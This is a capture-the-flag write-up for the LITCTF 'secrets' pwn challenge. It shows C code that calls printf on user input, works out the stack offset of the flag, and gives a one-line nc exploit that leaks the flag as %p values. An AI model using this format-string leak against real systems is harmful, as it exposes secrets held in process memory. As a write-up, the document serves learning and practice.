# pwn/secrets — LITCTF

**Category:** pwn · 278 pts · 21 solves
**Remote:** `nc 136.115.87.65 31779`

## TL;DR

`main()` loads the flag onto the stack, then calls `printf()` directly on
attacker input — a classic **format string** vulnerability. The flag begins at
positional argument `%14$`, so `%14$p.%15$p…%21$p` leaks it as little-endian
qwords.

## The bug

```c
int main() {
    setbuf(stdin, 0); setbuf(stdout, 0);
    int fd = open("flag.txt", O_RDONLY);   // fd -> [rbp-0x4]
    if (fd == -1) { puts("Error opening file"); exit(1); }

    char flagbuf[0x40];                     // rbp-0x50
    char userbuf[0x40];                     // rbp-0x90
    read(fd, flagbuf, 0x40);                // flag copied onto the stack
    read(0,  userbuf, 0x40);                // our input
    printf(userbuf);                        // <-- no format specifier
    puts("Nothing happened");
}
```

## Finding the offset

`userbuf` is at `rbp-0x90`, `flagbuf` at `rbp-0x50` — a gap of `0x40` = 8 qwords.
At the `printf` call `rsp == rbp-0x90`, so `[rsp+0]` is positional arg `%6$`, and
the flag (`[rsp+0x40]`) lands at `%14$`.

Confirmed locally:

```
%14$p → 0x667b46544354494c → "LITCTF{f"
%15$p → 0x67616c665f656b61 → "ake_flag"
...
```

## Exploit

Run from a machine with open network access:

```
python3 solve.py                 # defaults to 136.115.87.65:31779
python3 solve.py HOST PORT
```

Or by hand:

```
python3 -c "print('.'.join('%%%d\$p'%i for i in range(14,22)))" | nc 136.115.87.65 31779
```

then decode each `0x…` value as little-endian ASCII.
